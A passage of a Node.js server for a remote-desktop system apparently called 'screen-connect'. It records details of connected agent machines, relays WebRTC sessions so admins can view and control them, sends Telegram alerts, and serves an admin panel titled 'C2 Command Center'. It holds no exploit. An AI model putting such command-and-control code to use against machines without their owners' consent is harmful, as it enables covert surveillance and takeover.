 last_seen = ?,
 status = 'Online',
 os = COALESCE(?, os),
 arch = COALESCE(?, arch),
 user = COALESCE(?, user),
 ip = COALESCE(?, ip),
 serial_number = COALESCE(?, serial_number),
 fingerprint = COALESCE(?, fingerprint)
 WHERE id = ?
 `,
 args: [
 now,
 data.os || null,
 data.arch || null,
 data.user || null,
 data.ip || remoteAddress,
 data.serial_number || data.serial_number || data.serialNumber || uniqueId,
 data.fingerprint || uniqueId,
 uniqueId
 ]
 });

 logDB(`[AGENT] ðŸ”„ REJOIN: ${uniqueId} (${data.os || 'unknown'})`);



 await logUserEvent(
 uniqueId,
 'REJOIN',
 `Reconnected from ${data.ip || remoteAddress}`
 );
 }

// ==========================================
// TELEGRAM: ONLINE TRANSITION
// Handles both NEW users and returning users.
// ==========================================

if (!wasPreviouslyOnline) {

    const displayName =
        data.user ||
        memoryUsers[uniqueId]?.user ||
        uniqueId;

    notifyDesktopOnline(uniqueId, displayName);

    startFiveMinuteActiveNotification(
        uniqueId,
        displayName
    );

    logDB(
        `[TELEGRAM] Online notification triggered: ${uniqueId}`
    );
}

 // Notify all admins about this user update
 for (const client of wss.clients) {
 if (client.readyState === WebSocket.OPEN && client.isAdmin) {
 sendMessage(client, {
    type: 'user_update',
    id: uniqueId,
    status: 'Online',
    info: data,
    lastSeen: now
});
 }
 }
 }
 return;
 }

 // HEARTBEAT
 if (data.type === 'heartbeat') {
 if (!ws.isAdmin && ws.uniqueId) {
 const now = Date.now();

 // Update memory fallback
 if (memoryUsers[ws.uniqueId]) {
 memoryUsers[ws.uniqueId].last_seen = now;
 memoryUsers[ws.uniqueId].status = 'Online';
 }

 // Update Turso database
 try {
 const client = await getDB();

 await client.execute({
 sql: `
 UPDATE users
 SET last_seen = ?, status = 'Online'
 WHERE id = ?
 `,
 args: [now, ws.uniqueId]
 });

 await logUserEvent(
 ws.uniqueId,
 'HEARTBEAT',
 `Last seen: ${new Date(now).toISOString()}`
 );

 } catch (error) {
 console.error(
 `[HEARTBEAT] Database update failed for ${ws.uniqueId}:`,
 error.message
 );
 }

 // Notify admins of heartbeat to keep UI fresh without full refresh
 for (const client of wss.clients) {
 if (client.readyState === WebSocket.OPEN && client.isAdmin) {
 sendMessage(client, {
 type: 'heartbeat',
 id: ws.uniqueId,
 lastSeen: now
 });
 }
 }
 }
 return;
 }

// REPLACE THIS SECTION IN server.txt

 // WEBRTC SIGNALING - CORRECTED FLOW WITH DETAILED LOGGING

// =====================================================
// WEBRTC SIGNALING - SINGLE PEER CONNECTION ARCHITECTURE
// Native Agent <----> Administrator Browser
// Server acts ONLY as a signaling relay.
// =====================================================


// Find an administrator by its WebSocket connection ID.
function findAdminByConnectionId(adminId) {
    for (const client of wss.clients) {
        if (
            client.readyState === WebSocket.OPEN &&
            client.isAdmin &&
            client.id === adminId
        ) {
            return client;
        }
    }

    return null;
}


// Find an agent by its unique ID.
function getConnectedAgent(uniqueId) {
    const target = findAgentByUniqueID(String(uniqueId));

    if (
        target &&
        target.readyState === WebSocket.OPEN
    ) {
        return target;
    }

    return null;
}


// Send signaling messages safely.
function relayWebRTCMessage(target, payload, description) {
    if (!target || target.readyState !== WebSocket.OPEN) {
        logDB('[WEBRTC ERROR] Relay destination unavailable: ' + description);
        return false;
    }

    try {
        sendMessage(target, payload);

        logDB('[WEBRTC RELAY] ' + description);

        return true;

    } catch (error) {
        logDB('[WEBRTC ERROR] Relay failed: ' + error.message);
        return false;
    }
}


// =====================================================
// ADMIN JOIN REQUEST
// =====================================================
// MULTI-ADMIN VIEWER SESSIONS + CONTROLLER OWNERSHIP
// =====================================================

if (data.type === 'join' || data.type === 'request_join') {
    if (!ws.isAdmin) return;

    const targetId = String(data.targetId || '').trim();
    if (!targetId) return;

    const targetWs = getConnectedAgent(targetId);
    if (!targetWs) {
        sendMessage(ws, {
            type: 'join_rejected',
            targetId,
            reason: 'agent_not_connected'
        });
        return;
    }

    if (!(targetWs.viewerSessions instanceof Map)) {
        targetWs.viewerSessions = new Map();
    }

    const sessionId = String(
        data.sessionId || `${ws.id}_${targetId}_${Date.now()}`
    );

    const existing = targetWs.viewerSessions.get(sessionId);

    if (existing) {
        if (existing.adminId === ws.id) {
            sendMessage(ws, {
                type: 'join_already_active',
                targetId,
                sessionId
            });
        } else {
            sendMessage(ws, {
                type: 'join_rejected',
                targetId,
                reason: 'session_id_in_use'
            });
        }
        return;
    }

    targetWs.viewerSessions.set(sessionId, {
        adminId: ws.id,
        sessionId
    });

    // Keep legacy fields populated for any unrelated existing code.
    if (!targetWs.adminId) {
        targetWs.adminId = ws.id;
        targetWs.sessionId = sessionId;
    }

    logDB(`[VIEWER JOIN] Agent ${targetId}, admin ${ws.id}, session ${sessionId}`);

    relayWebRTCMessage(
        targetWs,
        { type: 'join', targetId, sessionId },
        `JOIN forwarded: ${targetId}, session ${sessionId}`
    );

    if (data.type === 'request_join') {
        await logUserEvent(
            targetId,
            'ADMIN_JOIN',
            `Admin ${ws.id} requested desktop access`
        );
    }

    return;
}


// AGENT -> THE CORRECT ADMIN: JOIN ACK
if (data.type === 'join_ack') {
    if (ws.isAdmin || !ws.uniqueId) return;

    const sessionId = String(data.sessionId || '');
    const viewer = ws.viewerSessions?.get(sessionId);
    const admin = viewer
        ? findAdminByConnectionId(viewer.adminId)
        : null;

    if (!admin) {
        logDB(`[JOIN ACK] No matching viewer for ${ws.uniqueId}, session ${sessionId}`);
        return;
    }

    relayWebRTCMessage(admin, {
        ...data,
        type: 'join_ack',
        targetId: ws.uniqueId,
        sessionId
    }, 'JOIN ACK routed to viewer');

    return;
}


// AGENT -> THE CORRECT ADMIN: SDP OFFER
if (data.type === 'offer') {
    if (ws.isAdmin || !ws.uniqueId || !data.sdp) return;

    const sessionId = String(data.sessionId || '');
    const viewer = ws.viewerSessions?.get(sessionId);
    const admin = viewer
        ? findAdminByConnectionId(viewer.adminId)
        : null;

    if (!admin) {
        logDB(`[OFFER] No matching viewer for ${ws.uniqueId}, session ${sessionId}`);
        return;
    }

    relayWebRTCMessage(admin, {
        type: 'offer',
        sdp: data.sdp,
        id: ws.uniqueId,
        targetId: ws.uniqueId,
        sessionId
    }, 'Agent offer routed to viewer');

    return;
}


// ADMIN -> AGENT: SDP ANSWER
if (data.type === 'answer') {
    if (!ws.isAdmin) return;

    const targetId = String(data.targetId || '').trim();
    const sessionId = String(data.sessionId || '');
    const targetWs = getConnectedAgent(targetId);
    const viewer = targetWs?.viewerSessions?.get(sessionId);

    if (!targetWs || !viewer || viewer.adminId !== ws.id || !data.sdp) {
        logDB(`[ANSWER] Rejected unauthorized or invalid answer: ${targetId}/${sessionId}`);
        return;
    }

    relayWebRTCMessage(targetWs, {
        type: 'answer',
        targetId,
        sessionId,
        sdp: data.sdp
    }, 'Admin answer routed to matching desktop peer');

    return;
}


// ICE CANDIDATES — BOTH DIRECTIONS
if (data.type === 'candidate' || data.type === 'ice_candidate') {
    if (!data.candidate) return;

    // AGENT -> ADMIN
    if (!ws.isAdmin) {
        if (!ws.uniqueId) return;

        const sessionId = String(data.sessionId || '');
        const viewer = ws.viewerSessions?.get(sessionId);
        const admin = viewer
            ? findAdminByConnectionId(viewer.adminId)
            : null;

        if (!admin) return;

        relayWebRTCMessage(admin, {
            type: 'candidate',
            targetId: ws.uniqueId,
            sessionId,
            candidate: data.candidate
        }, 'Agent ICE candidate routed to viewer');

        return;
    }

    // ADMIN -> AGENT
    const targetId = String(data.targetId || '').trim();
    const sessionId = String(data.sessionId || '');
    const targetWs = getConnectedAgent(targetId);
    const viewer = targetWs?.viewerSessions?.get(sessionId);

    if (!targetWs || !viewer || viewer.adminId !== ws.id) {
        logDB(`[ICE] Rejected unauthorized candidate: ${targetId}/${sessionId}`);
        return;
    }

    relayWebRTCMessage(targetWs, {
        type: 'ice_candidate',
        targetId,
        sessionId,
        candidate: data.candidate
    }, 'Admin ICE candidate routed to matching desktop peer');

    return;
}


// ADMIN REQUESTS OR TRANSFERS CONTROL
if (data.type === 'request_control') {
    if (!ws.isAdmin) return;

    const targetId = String(data.targetId || '').trim();
    const sessionId = String(data.sessionId || '');
    const targetWs = getConnectedAgent(targetId);
    const viewer = targetWs?.viewerSessions?.get(sessionId);

    if (!targetWs || !viewer || viewer.adminId !== ws.id) {
        sendMessage(ws, {
            type: 'control_denied',
            targetId,
            sessionId,
            reason: 'viewer_session_not_found'
        });
        return;
    }

    const previousController = targetWs.controllerSessionId || null;
   if (
    targetWs.controllerSessionId &&
    targetWs.controllerSessionId !== sessionId
) {
    ws.send(JSON.stringify({
        type: 'control_denied',
        targetId,
        sessionId,
        controllerSessionId: targetWs.controllerSessionId,
        reason: 'Another administrator already controls this session.'
    }));

    return;
}

targetWs.controllerSessionId = sessionId;

    const controlUpdate = {
        type: 'control_changed',
        targetId,
        controllerSessionId: sessionId,
        previousControllerSessionId: previousController
    };
    const adminName =
    ws.adminName ||
    ws.username ||
    ws.name ||
    ws.id ||
    'Administrator';

const targetName =
    memoryUsers[targetId]?.user ||
    targetId;

if (previousController !== sessionId) {
    notifyControlAcquired(adminName, targetName);

    logDB(
        `[TELEGRAM] Control notification: ${adminName} -> ${targetName}`
    );
}

    // Notify every connected viewer of the same agent.
    for (const [viewerSessionId, viewerInfo] of targetWs.viewerSessions) {
        const admin = findAdminByConnectionId(viewerInfo.adminId);
        if (admin) {
            sendMessage(admin, {
                ...controlUpdate,
                sessionId: viewerSessionId,
                isController: viewerSessionId === sessionId
            });
        }
    }

    // Tell the desktop which viewer is authorized to send input.
    relayWebRTCMessage(
        targetWs,
        controlUpdate,
        `Control granted to session ${sessionId}`
    );

    logDB(`[CONTROL] Agent ${targetId}: ${previousController || 'none'} -> ${sessionId}`);
    return;
}


// ADMIN ENDS ONLY ITS OWN VIEWER SESSION
if (data.type === 'leave' || data.type === 'leave_session') {
    if (!ws.isAdmin) return;

    const targetId = String(data.targetId || '').trim();
    const sessionId = String(data.sessionId || '');
    const targetWs = getConnectedAgent(targetId);
    const viewer = targetWs?.viewerSessions?.get(sessionId);

    if (!targetWs || !viewer || viewer.adminId !== ws.id) return;

    targetWs.viewerSessions.delete(sessionId);

    const wasController = targetWs.controllerSessionId === sessionId;

    if (wasController) {
        targetWs.controllerSessionId = null;
    }

    // Close only this admin's peer on the desktop.
    relayWebRTCMessage(targetWs, {
        type: 'leave',
        targetId,
        sessionId
    }, `Viewer session ${sessionId} ended`);

    // If the controller left, make control available again.
    if (wasController) {
        for (const [remainingId, remainingViewer] of targetWs.viewerSessions) {
            const admin = findAdminByConnectionId(remainingViewer.adminId);
            if (admin) {
                sendMessage(admin, {
                    type: 'control_changed',
                    targetId,
                    sessionId: remainingId,
                    controllerSessionId: null,
                    isController: false
                });
            }
        }

        relayWebRTCMessage(targetWs, {
            type: 'control_changed',
            targetId,
            controllerSessionId: null
        }, 'Controller left; control is available');
    }

    // Update legacy fields without assigning ownership to a viewer.
    if (targetWs.adminId === ws.id) {
        const next = targetWs.viewerSessions.values().next().value;
        targetWs.adminId = next?.adminId || null;
        targetWs.sessionId = next?.sessionId || null;
    }

    logDB(`[VIEWER LEAVE] Agent ${targetId}, admin ${ws.id}, session ${sessionId}`);
    return;
}

 

 } catch (error) {
 logDB(`[ERR] âŒ Message processing error: ${error.message}`);
 }
 });

ws.on('pong', () => {
    ws.isAlive = true;
    ws.missedPongs = 0;
});
 ws.on('close', async () => {


if (ws.isAdmin) {
    for (const client of wss.clients) {
        if (client.isAdmin || !(client.viewerSessions instanceof Map)) {
            continue;
        }

        const removedSessions = [];

        for (const [sessionId, viewerInfo] of client.viewerSessions) {
            if (viewerInfo.adminId === ws.id) {
                removedSessions.push(sessionId);
            }
        }

        for (const sessionId of removedSessions) {
            client.viewerSessions.delete(sessionId);

            relayWebRTCMessage(client, {
                type: 'leave',
                targetId: client.uniqueId,
                sessionId
            }, `Disconnected administrator viewer ${sessionId} removed`);

            if (client.controllerSessionId === sessionId) {
                client.controllerSessionId = null;

                for (const [remainingId, remainingViewer] of client.viewerSessions) {
                    const remainingAdmin = findAdminByConnectionId(
                        remainingViewer.adminId
                    );

                    if (remainingAdmin) {
                        sendMessage(remainingAdmin, {
                            type: 'control_changed',
                            targetId: client.uniqueId,
                            sessionId: remainingId,
                            controllerSessionId: null,
                            isController: false
                        });
                    }
                }

                relayWebRTCMessage(client, {
                    type: 'control_changed',
                    targetId: client.uniqueId,
                    controllerSessionId: null
                }, 'Disconnected controller released');
            }

            logDB(
                '[WEBRTC] Removed disconnected administrator session: ' +
                client.uniqueId + ' / ' + sessionId
            );
        }

        // Update legacy fields without transferring control.
        if (client.adminId === ws.id || removedSessions.length > 0) {
            const nextViewer = client.viewerSessions.values().next().value;

            client.adminId = nextViewer?.adminId || null;
            client.sessionId = nextViewer?.sessionId || null;
        }
    }
}
logDB('[WS CLOSE DIAGNOSTIC] ' + JSON.stringify({
    id: ws.id,
    isAdmin: ws.isAdmin,
    uniqueId: ws.uniqueId,
    adminId: ws.adminId,
    sessionId: ws.sessionId,
    readyState: ws.readyState
}));

 logDB(`[-] Client Disconnected: ${ws.id}`);
// ==========================================
// AGENT DISCONNECT - RECONNECT GRACE PERIOD
// ==========================================

if (!ws.isAdmin && ws.uniqueId) {

    const uniqueId = ws.uniqueId;

    // Preserve viewer sessions and controller ownership.
    agentSessionState.set(uniqueId, {
        viewerSessions:
            ws.viewerSessions instanceof Map
                ? ws.viewerSessions
                : new Map(),

        controllerSessionId:
            ws.controllerSessionId || null,

        adminId: ws.adminId || null,
        sessionId: ws.sessionId || null
    });

    // Another connection may already have replaced this one.
    if (isAgentConnected(uniqueId, ws)) {
        logDB(
            `[AGENT] Replacement connection already active: ${uniqueId}`
        );
    } else {

        // Replace any previous pending disconnect timer.
        const existingTimer = agentDisconnectTimers.get(uniqueId);

        if (existingTimer) {
            clearTimeout(existingTimer);
        }

        logDB(
            `[AGENT] Connection lost. Waiting ${AGENT_RECONNECT_GRACE_MS / 1000}s before Offline: ${uniqueId}`
        );

        const disconnectTimer = setTimeout(async () => {

            agentDisconnectTimers.delete(uniqueId);

            // A replacement connection arrived.
            if (isAgentConnected(uniqueId)) {
                logDB(
                    `[AGENT] Reconnected within grace period: ${uniqueId}`
                );
                return;
            }

            const disconnectTime = Date.now();

            try {

                if (memoryUsers[uniqueId]) {
                    memoryUsers[uniqueId].status = 'Offline';
                    memoryUsers[uniqueId].last_seen = disconnectTime;
                }

                const client = await getDB();

                await client.execute({
                    sql: `
                        UPDATE users
                        SET status = 'Offline'
                        WHERE id = ?
                    `,
                    args: [uniqueId]
                });

                // Recheck after the database operation.
                if (isAgentConnected(uniqueId)) {

                    const reconnectTime = Date.now();

                    if (memoryUsers[uniqueId]) {
                        memoryUsers[uniqueId].status = 'Online';
                        memoryUsers[uniqueId].last_seen = reconnectTime;
                    }

                    await client.execute({
                        sql: `
                            UPDATE users
                            SET status = 'Online', last_seen = ?
                            WHERE id = ?
                        `,
                        args: [reconnectTime, uniqueId]
                    });

                    logDB(
                        `[AGENT] Reconnection protected during Offline update: ${uniqueId}`
                    );

                    return;
                }

               
               // Genuine Offline transition.
stopFiveMinuteActiveNotification(uniqueId);

logDB(`[AGENT] Offline: ${uniqueId}`);

// Telegram Offline notification.
const offlineDisplayName =
    memoryUsers[uniqueId]?.user || uniqueId;

notifyDesktopOffline(
    uniqueId,
    offlineDisplayName
);

logDB(
    `[TELEGRAM] Offline notification triggered: ${uniqueId}`
);

await logUserEvent(
    uniqueId,
    'OFFLINE',
    `Disconnected at ${new Date(disconnectTime).toISOString()}`
);
                // Notify administrators.
                broadcastToAdmins(ws, {
                    type: 'user_update',
                    id: uniqueId,
                    status: 'Offline',
                    lastSeen: disconnectTime
                });

                logDB(
                    `[AGENT] Confirmed Offline after reconnect grace: ${uniqueId}`
                );

                // The grace period has expired. Discard the saved
                // viewer state; a later connection starts fresh.
                agentSessionState.delete(uniqueId);

            } catch (error) {
                logDB(
                    `[AGENT] Offline transition error for ${uniqueId}: ${error.message}`
                );
            }

        }, AGENT_RECONNECT_GRACE_MS);

        agentDisconnectTimers.set(uniqueId, disconnectTimer);
    }
}

 broadcastToAdmins(ws, { type: 'refresh_users' });
 });

 ws.on('error', (error) => {
 logDB(`[WS ERR] ${ws.id}: ${error.message}`);
 });
});

// =====================================================
// WEBSOCKET HEARTBEAT
// =====================================================

// =====================================================
// WEBSOCKET HEARTBEAT - TOLERANT CONNECTION MONITOR
// =====================================================

const heartbeat = setInterval(() => {

    for (const ws of wss.clients) {

        if (ws.readyState !== WebSocket.OPEN) {
            continue;
        }

        // Initialise missed-pong counter.
        if (typeof ws.missedPongs !== 'number') {
            ws.missedPongs = 0;
        }

        // Allow temporary network delays.
        if (ws.isAlive === false) {

            ws.missedPongs++;

            logDB(
                `[WS HEARTBEAT] Missed pong ${ws.missedPongs}/5 for ${ws.uniqueId || ws.id}`
            );

            // Only terminate after five consecutive missed responses.
            if (ws.missedPongs >= 5) {

                logDB(
                    `[WS HEARTBEAT] Connection unresponsive after 5 checks: ${ws.uniqueId || ws.id}`
                );

                ws.terminate();
                continue;
            }

        } else {

            // A successful pong resets the missed-response counter.
            ws.missedPongs = 0;
        }

        ws.isAlive = false;

        try {
            ws.ping();
        } catch (error) {

            logDB(
                `[WS HEARTBEAT ERROR] ${ws.uniqueId || ws.id}: ${error.message}`
            );
        }
    }

}, 30000);

wss.on('close', () => {
    clearInterval(heartbeat);
});


// =====================================================
// =====================================================
// RENDER PERSISTENT NODE SERVER
// =====================================================

const PORT = Number(process.env.PORT) || 10000;
const HOST = '0.0.0.0';

function sendJSON(res, statusCode, data) {
    res.writeHead(statusCode, {
        'Content-Type': 'application/json; charset=utf-8',
        'Cache-Control': 'no-store'
    });

    res.end(JSON.stringify(data));
}

const server = http.createServer(async (req, res) => {
    let requestURL;

    try {
        requestURL = new URL(
            req.url,
            `http://${req.headers.host || 'localhost'}`
        );
    } catch (error) {
        res.writeHead(400);
        res.end('Bad Request');
        return;
    }

    const pathname = requestURL.pathname;

    // HEALTH CHECK
    if (req.method === 'GET' && pathname === '/health') {
        try {
            const client = await getDB();

            await client.execute('SELECT 1 AS health_check');

            return sendJSON(res, 200, {
                status: 'ok',
                service: 'screen-connect',
                database: 'connected',
                uptime: process.uptime(),
                db_type: 'turso/libsql',
                db_ready: true,
                timestamp: new Date().toISOString()
            });

        } catch (error) {
            console.error('[HEALTH] Database check failed:', error);

            return sendJSON(res, 503, {
                status: 'degraded',
                service: 'screen-connect',
                database: 'disconnected',
                uptime: process.uptime(),
                db_type: 'turso/libsql',
                db_ready: false,
                error: error.message,
                timestamp: new Date().toISOString()
            });
        }
    }

    // ADMIN DASHBOARD
    if (
        req.method === 'GET' &&
        (pathname === '/' || pathname === '/admin.html')
    ) {
        res.writeHead(200, {
            'Content-Type': 'text/html; charset=utf-8',
            'Cache-Control': 'no-store'
        });

        res.end(adminHTML);
        return;
    }

    // BASIC SERVER STATUS
    if (req.method === 'GET' && pathname === '/status') {
        return sendJSON(res, 200, {
            status: 'running',
            service: 'screen-connect',
            uptime: process.uptime(),
            websocket_clients: wss.clients.size,
            timestamp: new Date().toISOString()
        });
    }

    res.writeHead(404, {
        'Content-Type': 'text/plain; charset=utf-8'
    });

    res.end('Not Found');
});

// WEBSOCKET UPGRADE HANDLING
server.on('upgrade', (req, socket, head) => {
    const upgradeHeader = String(req.headers.upgrade || '').toLowerCase();

    if (upgradeHeader !== 'websocket') {
        socket.destroy();
        return;
    }

    if (server.listening === false) {
        socket.destroy();
        return;
    }

    try {
        wss.handleUpgrade(req, socket, head, (ws) => {
            wss.emit('connection', ws, req);
        });
    } catch (error) {
        console.error('[WS UPGRADE ERROR]', error.message);
        socket.destroy();
    }
});

// HTTP SERVER ERROR HANDLING
server.on('error', (error) => {
    console.error('[HTTP SERVER ERROR]', error);

    if (error.code === 'EADDRINUSE') {
        console.error(`[HTTP] Port ${PORT} is already in use.`);
    }
});

// START SERVER
server.listen(PORT, HOST, () => {
    console.log('======================================');
    console.log('[RENDER] SCREEN CONNECT SERVER STARTED');
    console.log(`[HTTP] Listening on ${HOST}:${PORT}`);
    console.log('[HTTP] Health endpoint: /health');
    console.log('[HTTP] Status endpoint: /status');
    console.log('[WS] WebSocket upgrades enabled');
    console.log(`[PROCESS] PID: ${process.pid}`);
    console.log('======================================');
});

// GRACEFUL SHUTDOWN
let isShuttingDown = false;

function gracefulShutdown(signal) {
    if (isShuttingDown) return;

    isShuttingDown = true;

    console.log(`[SHUTDOWN] Received ${signal}. Closing connections...`);

    clearInterval(heartbeat);

    for (const client of wss.clients) {
        try {
            client.close(1001, 'Server shutting down');
        } catch (error) {
            console.error('[SHUTDOWN] WebSocket close error:', error.message);
        }
    }

    server.close(() => {
        console.log('[SHUTDOWN] HTTP server closed.');
        process.exit(0);
    });

    const forceExit = setTimeout(() => {
        console.error('[SHUTDOWN] Forced shutdown after timeout.');
        process.exit(1);
    }, 10000);

    forceExit.unref();
}

process.once('SIGTERM', () => gracefulShutdown('SIGTERM'));
process.once('SIGINT', () => gracefulShutdown('SIGINT'));


// =====================================================
// ADMIN PANEL HTML
// UPDATED: ADDED FINGERPRINT COLUMN TO TABLE
// UPDATED: ADDED WEBRTC SIGNALLING LOGIC
// =====================================================

const adminHTML = `
<!DOCTYPE html>
<html lang="en">
<head>
 <meta charset="UTF-8">
 <meta name="viewport" content="width=device-width, initial-scale=1.0">
 <title>C2 Command Center</title>
 <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
 <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
 <style>
 :root {
 --bg-base: #080b12;
 --bg-surface: #0f1523;
 --bg-surface-hover: #182033;
 --bg-glass: rgba(15, 21, 35, 0.7);
 --text-main: #e2e8f0;
 --text-muted: #64748b;
 --accent: #0ea5e9;
 --accent-glow: rgba(14, 165, 233, 0.4);
 --success: #10b981;
 --success-glow: rgba(16, 185, 129, 0.3);
 --border: #1e293b;
 --border-light: rgba(255, 255, 255, 0.05);
 }

 * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Inter', sans-serif; }

 body {
 background-color: var(--bg-base);
 color: var(--text-main);
 display: flex;
 height: 100vh;
 overflow: hidden;
 background-image:
 radial-gradient(circle at 15% 50%, rgba(14, 165, 233, 0.05), transparent 25%),
 radial-gradient(circle at 85% 30%, rgba(16, 185, 129, 0.03), transparent 25%);
 }

 .sidebar {
 width: 260px;
 background-color: var(--bg-glass);
 backdrop-filter: blur(12px);
 border-right: 1px solid var(--border-light);
 display: flex;
 flex-direction: column;
 padding: 24px 0;
 z-index: 10;
 }

 .logo-area {
 padding: 0 24px 32px 24px;
 font-size: 1.25rem;
 font-weight: 700;
 letter-spacing: -0.5px;
 display: flex;
 align-items: center;
 gap: 12px;
 color: #fff;
 }

 .logo-area i {
 color: var(--accent);
 font-size: 1.4rem;
 filter: drop-shadow(0 0 8px var(--accent-glow));
 }

 .nav-menu {
 flex: 1;
 overflow-y: auto;
 display: flex;
 flex-direction: column;
 gap: 4px;
 padding: 0 12px;
 }

 .nav-item {
 padding: 12px 16px;
 display: flex;
 align-items: center;
 gap: 14px;
 color: var(--text-muted);
 cursor: pointer;
 transition: all 0.2s ease;
 text-decoration: none;
 font-size: 0.9rem;
 font-weight: 500;
 border-radius: 8px;
 position: relative;
 }

 .nav-item:hover {
 background-color: var(--bg-surface-hover);
 color: var(--text-main);
 }

 .nav-item.active {
 background: linear-gradient(90deg, rgba(14, 165, 233, 0.15) 0%, transparent 100%);
 color: var(--accent);
 border-left: 3px solid var(--accent);
 border-radius: 4px 8px 8px 4px;
 }

 .nav-item i {
 width: 20px;
 text-align: center;
 font-size: 1.1rem;
 }

 .build-btn-container {
 padding: 24px;
 border-top: 1px solid var(--border-light);
 }

 .build-btn {
 width: 100%;
 padding: 12px;
 background: linear-gradient(135deg, var(--accent), #0284c7);
 color: #fff;
 border: none;
 border-radius: 8px;
 font-weight: 600;
 font-size: 0.9rem;
 cursor: pointer;
 transition: all 0.3s ease;
 display: flex;
 justify-content: center;
 align-items: center;
 gap: 8px;
 box-shadow: 0 4px 12px var(--accent-glow);
 }

 .build-btn:hover {
 transform: translateY(-1px);
 box-shadow: 0 6px 16px var(--accent-glow);
 }

 .main-content {
 flex: 1;
 display: flex;
 flex-direction: column;
 overflow: hidden;
 position: relative;
 }

 .top-header {
 height: 72px;
 display: flex;
 align-items: center;
 justify-content: space-between;
 padding: 0 32px;
 border-bottom: 1px solid var(--border-light);
 background-color: var(--bg-glass);
 backdrop-filter: blur(12px);
 z-index: 5;
 }

 .search-bar {
 display: flex;
 align-items: center;
 background-color: var(--bg-surface);
 border: 1px solid var(--border-light);
 border-radius: 8px;
 padding: 10px 16px;
 width: 380px;
 transition: all 0.3s ease;
 }

 .search-bar:focus-within {
 border-color: var(--accent);
 box-shadow: 0 0 0 3px var(--accent-glow);
 }

 .search-bar i {
 color: var(--text-muted);
 margin-right: 12px;
 }

 .search-bar input {
 background: transparent;
 border: none;
 color: var(--text-main);
 width: 100%;
 outline: none;
 font-size: 0.9rem;
 }

 .header-actions {
 display: flex;
 gap: 24px;
 color: var(--text-muted);
 font-size: 1.1rem;
 }

 .header-actions i {
 cursor: pointer;
 transition: color 0.2s;
 }

 .header-actions i:hover {
 color: var(--text-main);
 }

 .content-body {
 padding: 32px;
 overflow-y: auto;
 flex: 1;
 }

 .page-title {
 font-size: 1.6rem;
 font-weight: 600;
 margin-bottom: 24px;
 letter-spacing: -0.5px;
 }

 .stats-grid {
 display: grid;
 grid-template-columns: repeat(auto-fit, minmax(220px, 1fr));
 gap: 20px;
 margin-bottom: 32px;
 }

 .stat-card {
 background-color: var(--bg-surface);
 border: 1px solid var(--border-light);
 border-radius: 12px;
 padding: 24px;
 display: flex;
 flex-direction: column;
 gap: 12px;
 position: relative;
 overflow: hidden;
 transition: transform 0.2s;
 }

 .stat-card:hover {
 transform: translateY(-2px);
 border-color: rgba(255,255,255,0.1);
 }

 .stat-card::before {
 content: '';
 position: absolute;
 top: 0; left: 0; width: 100%; height: 2px;
 background: linear-gradient(90deg, transparent, var(--border-light), transparent);
 }

 .stat-card .title {
 color: var(--text-muted);
 font-size: 0.8rem;
 text-transform: uppercase;
 letter-spacing: 1px;
 font-weight: 600;
 }

 .stat-card .value {
 font-size: 2.2rem;
 font-weight: 700;
 }

 .stat-card .value.online { color: var(--success); text-shadow: 0 0 12px var(--success-glow); }
 .stat-card .value.accent { color: var(--accent); text-shadow: 0 0 12px var(--accent-glow); }

 .data-panel {
 background-color: var(--bg-surface);
 border: 1px solid var(--border-light);
 border-radius: 12px;
 overflow: hidden;
 }

 .panel-header {
 padding: 20px 24px;
 border-bottom: 1px solid var(--border-light);
 font-weight: 600;
 display: flex;
 justify-content: space-between;
 align-items: center;
 background: rgba(255,255,255,0.01);
 }

 .table-header {
 display: grid;
 grid-template-columns: 60px 2fr 1.5fr 1fr 1fr 1fr 1fr;
 padding: 16px 24px;
 background-color: rgba(0, 0, 0, 0.2);
 color: var(--text-muted);
 font-size: 0.75rem;
 text-transform: uppercase;
 letter-spacing: 1px;
 font-weight: 600;
 border-bottom: 1px solid var(--border-light);
 }

 .table-row {
 display: grid;
 grid-template-columns: 60px 2fr 1.5fr 1fr 1fr 1fr 1fr;
 padding: 18px 24px;
 border-bottom: 1px solid var(--border-light);
 align-items: center;
 transition: all 0.2s ease;
 cursor: pointer;
 }

 .table-row:hover {
 background-color: var(--bg-surface-hover);
 transform: scale(1.002);
 }

 .table-row:last-child {
 border-bottom: none;
 }

 .custom-checkbox {
 width: 20px;
 height: 20px;
 border: 2px solid var(--text-muted);
 border-radius: 6px;
 display: flex;
 justify-content: center;
 align-items: center;
 transition: all 0.2s;
 }

 .table-row:hover .custom-checkbox {
 border-color: var(--accent);
 }

 .machine-info {
 display: flex;
 flex-direction: column;
 gap: 6px;
 }

 .machine-info .name {
 font-weight: 500;
 display: flex;
 align-items: center;
 gap: 10px;
 color: #fff;
 }

 .machine-info .name i {
 color: var(--accent);
 font-size: 1.1rem;
 }

 .machine-info .company {
 font-size: 0.8rem;
 color: var(--text-muted);
 }

 .status {
 display: flex;
 align-items: center;
 gap: 10px;
 font-size: 0.9rem;
 font-weight: 500;
 }

 .status-dot {
 width: 8px;
 height: 8px;
 border-radius: 50%;
 }

 .status-dot.online {
 background-color: var(--success);
 box-shadow: 0 0 10px var(--success);
 }

 .status-dot.offline {
 background-color: var(--text-muted);
 }

 .modal-overlay {
 position: fixed;
 top: 0; left: 0; width: 100vw; height: 100vh;
 background: rgba(0, 0, 0, 0.8);
 backdrop-filter: blur(8px);
 display: flex;
 justify-content: center;
 align-items: center;
 z-index: 1000;
 opacity: 0;
 pointer-events: none;
 transition: opacity 0.3s ease;
 }

 .modal-overlay.active {
 opacity: 1;
 pointer-events: all;
 }

 .session-container {
 width: 85vw;
 height: 85vh;
 background: #000;
 border: 1px solid var(--border);
 border-radius: 12px;
 display: flex;
 flex-direction: column;
 overflow: hidden;
 box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.8), 0 0 0 1px var(--border-light);
 transform: scale(0.95);
 transition: transform 0.3s cubic-bezier(0.175, 0.885, 0.32, 1.275);
 }

 .modal-overlay.active .session-container {
 transform: scale(1);
 }

 .session-toolbar {
 height: 50px;
 background: #0f1523;
 border-bottom: 1px solid var(--border-light);
 display: flex;
 align-items: center;
 justify-content: space-between;
 padding: 0 20px;
 }

 .session-title {
 font-size: 0.9rem;
 font-weight: 500;
 display: flex;
 align-items: center;
 gap: 10px;
 }

 .session-title .dot {
 width: 8px; height: 8px;
 background: var(--success);
 border-radius: 50%;
